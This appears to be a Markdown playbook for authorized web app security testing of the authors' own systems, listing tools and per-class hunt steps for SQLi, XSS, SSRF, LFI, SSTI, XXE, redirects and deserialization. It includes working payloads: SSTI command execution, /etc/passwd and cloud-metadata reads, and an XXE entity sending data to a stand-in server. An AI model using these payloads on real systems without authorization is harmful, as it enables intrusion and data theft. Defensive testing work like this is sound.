# Vulnerability classes — hunt playbook

Per-class hunt methodology, tools, and payloads for web app security assessment of our own systems.
Sources: [Claude-BugHunter](https://github.com/elementalsouls/Claude-BugHunter) (83 skills, 681 HackerOne patterns),
[Anthropic-Cybersecurity-Skills](https://github.com/mukul975/Anthropic-Cybersecurity-Skills) (817 skills, ATT&CK mapped),
[Signal Labs](https://signal-labs.com/trainings/vulnerability-research-fuzzing/) (fuzzing methodology),
[RedTeam-Tools](https://github.com/A-poc/RedTeam-Tools) (tool index).

## Tool matrix

Install what you need. The harness uses whatever is available.

| Tool | What | Install | Used by |
|------|------|---------|---------|
| nuclei | Template-based vuln scanner (9000+ templates) | `brew install nuclei` | VDH hunt stage, all classes |
| nmap | Port/service scan | `brew install nmap` | VDH recon |
| feroxbuster | Forced browsing / content discovery | `brew install feroxbuster` | Recon, auth |
| ffuf | Web fuzzer (params, paths, headers) | `brew install ffuf` | SQLi, XSS, SSRF, LFI |
| sqlmap | SQL injection detection + exploitation | `brew install sqlmap` | SQLi |
| dalfox | XSS scanner with DOM analysis | `go install github.com/hahwul/dalfox/v2@latest` | XSS |
| httpx | HTTP probe with tech fingerprinting | `go install github.com/projectdiscovery/httpx/cmd/httpx@latest` | Recon |
| katana | Crawler / endpoint discovery | `go install github.com/projectdiscovery/katana/cmd/katana@latest` | Recon, all classes |
| subfinder | Subdomain enumeration | `go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest` | Recon |
| gau | Fetch known URLs from Wayback/commoncrawl | `go install github.com/lc/gau/v2/cmd/gau@latest` | Recon |
| trufflehog | Secrets in git history | `brew install trufflehog` | Secrets |
| subzy | Subdomain takeover checker | `go install github.com/PentestPad/subzy@latest` | Subdomain takeover |

## Hunt classes

### 1. SQL Injection (SQLi)

**Where:** Any parameter that touches a database — search, login, filter, sort, ID lookups.

**Method:**
1. Crawl with katana/gau to find parameterised URLs
2. Fuzz each param with ffuf using a SQLi wordlist
3. Confirm with sqlmap `--level=2 --risk=1 --batch`
4. For blind: boolean (`' OR 1=1--` vs `' OR 1=2--`), time-based (`'; WAITFOR DELAY '0:0:0'--`)
5. Check error messages for DB engine fingerprint

**Payloads (detection-only):**
```
'
' OR '1'='1
' OR '1'='2
'; SELECT 1--
1 UNION SELECT NULL--
```

**Tools:** sqlmap, ffuf, nuclei (`-tags sqli`)

**False positive check:** WAF blocks, generic error pages, URL-encoded reflection without interpretation.

---

### 2. Cross-Site Scripting (XSS)

**Where:** Reflected — search, error messages, URL params reflected in page. Stored — comments, profiles, file names, any user-submitted content rendered later.

**Method:**
1. Find reflection points with katana + manual param injection
2. Test context: HTML body, attribute, JavaScript, URL, JSON
3. Per context: `<script>`, `" onmouseover=`, `<svg/onload=`, `javascript:`, template injection
4. Check encoding: entity, URL, double-encode, Unicode bypass
5. CSP header — does it block inline scripts?

**Payloads (per context):**
```
HTML body:    <script>alert(1)</script>
Attribute:    " onfocus="alert(1)" autofocus="
JS string:   '-alert(1)-'
URL:          javascript:alert(1)
Template:     {{7*7}}  ${7*7}
```

**Tools:** dalfox, nuclei (`-tags xss`), ffuf with XSS wordlist

**False positive check:** Encoded output, CSP with nonce, reflection in non-executable context (JSON `Content-Type: application/json`).

---

### 3. Server-Side Request Forgery (SSRF)

**Where:** Any param that takes a URL, hostname, or IP — webhooks, callbacks, imports, proxies, image fetchers, PDF generators, URL previews.

**Method:**
1. Find URL-accepting params (url=, link=, redirect=, callback=, feed=, proxy=, img=)
2. Point to a Burp Collaborator / interactsh callback
3. Test internal access: `http://127.0.0.1`, `http://[::1]`, `http://0x7f000001`
4. Try cloud metadata: `http://169.254.169.254/latest/meta-data/` (AWS), `http://metadata.google.internal/`
5. Protocol smuggling: `gopher://`, `file:///etc/passwd`, `dict://`
6. Bypass filters: DNS rebinding, URL-encoding, IP format tricks, redirect chains

**Tools:** nuclei (`-tags ssrf`), ffuf, interactsh (`go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest`)

---

### 4. Broken Access Control / IDOR

**Where:** Any endpoint with an object ID — user profiles, documents, API resources. Any admin/privileged endpoint.

**Method:**
1. Map all endpoints and their auth requirements
2. Test horizontal: access another user's resource by changing the ID
3. Test vertical: access admin endpoints as a regular user
4. Method tampering: GET→POST→PUT→DELETE→PATCH on the same endpoint
5. Path traversal in routes: `/api/users/../admin`, `//admin`, `/ADMIN`
6. Parameter pollution: `?id=1&id=2`

**Tools:** feroxbuster (forced browsing), ffuf (ID enumeration), Burp (manual)

**False positive check:** Intentionally public data (archives, public APIs). Sequential IDs alone are not IDOR — you need to prove access to data that should be restricted.

---

### 5. Path Traversal / Local File Inclusion (LFI)

**Where:** File parameters, template inclusion, language/theme selectors, download endpoints.

**Method:**
1. Find file-referencing params (file=, path=, template=, lang=, page=, include=)
2. Test: `../../../etc/passwd`, `....//....//etc/passwd` (double-encoding), `..%252f..%252fetc/passwd`
3. Null byte: `../../../etc/passwd%00` (older systems)
4. Windows: `..\..\..\windows\win.ini`
5. Wrapper abuse: `php://filter/convert.base64-encode/resource=`, `expect://`, `data://`

**Payloads:**
```
../../../../etc/passwd
....//....//....//etc/passwd
..%252f..%252f..%252fetc/passwd
/proc/self/environ
php://filter/convert.base64-encode/resource=index.php
```

**Tools:** nuclei (`-tags lfi`), ffuf with LFI wordlist

---

### 6. Server-Side Template Injection (SSTI)

**Where:** User input rendered by a template engine — email templates, PDF generators, report builders, CMS content.

**Method:**
1. Inject math probe: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`
2. If `49` appears: confirm engine by trying engine-specific payloads
3. Jinja2: `{{config}}`, `{{''.__class__.__mro__}}`
4. Twig: `{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}`
5. Freemarker: `${"freemarker.template.utility.Execute"?new()("id")}`

**Tools:** nuclei (`-tags ssti`), tplmap (`pip install tplmap`)

---

### 7. XML External Entity (XXE)

**Where:** XML file uploads, SOAP endpoints, SVG uploads, SAML, RSS imports, Office document processors.

**Method:**
1. Find XML-accepting endpoints (Content-Type: application/xml, text/xml, multipart with XML)
2. Inject basic XXE: `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`
3. Blind XXE via out-of-band: `<!ENTITY xxe SYSTEM "http://your-server/exfil">`
4. Test SVG upload: embed XXE in SVG `<svg>` with entity declaration

**Tools:** nuclei (`-tags xxe`)

---

### 8. Open Redirect

**Where:** Login redirects (redirect_to=, next=, return=, goto=, url=), OAuth callbacks.

**Method:**
1. Find redirect params in login/logout/OAuth flows
2. Test: `//evil.com`, `\/\/evil.com`, `https://evil.com`, `//evil.com%2F%2F`, `/\evil.com`
3. Check if it's client-side (meta refresh, JS) or server-side (301/302 Location header)

**Priority note:** Rate above P5 only if you can demonstrate chaining to account takeover or token theft. A bare open redirect is usually a hardening note.

**Tools:** nuclei (`-tags redirect`)

---

### 9. Insecure Deserialization

**Where:** Serialised objects in cookies, headers, POST bodies — Java (Base64 blobs), PHP (`O:4:...`), Python (pickle), .NET (ViewState).

**Method:**
1. Look for serialised data signatures in cookies/params
2. Java: Base64 → `aced0005` magic bytes → ysoserial
3. PHP: `O:` prefix → craft object injection
4. .NET: ViewState → check MAC validation disabled

**Tools:** ysoserial (`java -jar ysoserial.jar`), nuclei (`-tags deserialization`)

---

### 10. API-Specific

**Where:** REST, GraphQL, gRPC endpoints.

**Method:**
1. Find API surface: `/api`, `/graphql`, `/swagger.json`, `/openapi.yaml`, `/.well-known/`
2. GraphQL: introspection query, query batching, field suggestion abuse
3. REST: mass assignment (extra fields in POST/PUT), verb tampering, pagination bypass
4. Auth: missing auth on individual endpoints, JWT none-algorithm, weak secrets

**Tools:** nuclei (`-tags api`), graphql-cop, jwt_tool

---

## Fuzzing methodology (Signal Labs approach)

For deeper vuln research beyond template scanning:

1. **Attack surface analysis** — map inputs: URL params, headers, cookies, file uploads, WebSocket messages, API bodies
2. **Harness** — build a minimal reproduction: one endpoint, one input, one expected behavior
3. **Mutation** — fuzz each input with mutations: bit flips, boundary values, format strings, long strings, special characters
4. **Coverage** — if you can instrument (open source targets), track code paths hit by each mutation
5. **Crash triage** — unique crashes → root cause → exploitability assessment
6. **Persistent fuzzing** — keep the harness running; new code paths = new bugs

For web apps without source code, this translates to: crawl → parameterise → fuzz each param → triage responses (500s, timeouts, different response lengths, error messages).

## Per-scope filtering

The VDH's `--scope` flag loads a JSON profile that filters findings by class.
`scopes/own-system.example.json` excludes:

- Missing headers, TLS, version disclosure, clickjacking, autocomplete, cookies, CORS, directory listing, verbose errors, host header injection, content spoofing

Only findings with **demonstrated exploitability** survive the filter.

## Claude-BugHunter integration

[Claude-BugHunter](https://github.com/elementalsouls/Claude-BugHunter) can be installed alongside this skill:

```bash
npx skills add elementalsouls/Claude-BugHunter
```

It provides per-class `hunt-*` skills (58 web classes), a `cbh` CLI for recon orchestration,
HackerOne MCP (not used here: findings go to a fix ticket), and a 7-Question Gate before filing. Its skills trigger by
topic — no invocation needed.

## Anthropic-Cybersecurity-Skills integration

[Anthropic-Cybersecurity-Skills](https://github.com/mukul975/Anthropic-Cybersecurity-Skills) adds 817 skills with ATT&CK/D3FEND/ATLAS mappings:

```bash
npx skills add mukul975/Anthropic-Cybersecurity-Skills
```

Coverage beyond this skill: cloud attack emulation, container escape, AI/LLM security (garak/PyRIT),
supply chain (SLSA/Sigstore), smart contract audits, DFIR, and threat hunting.
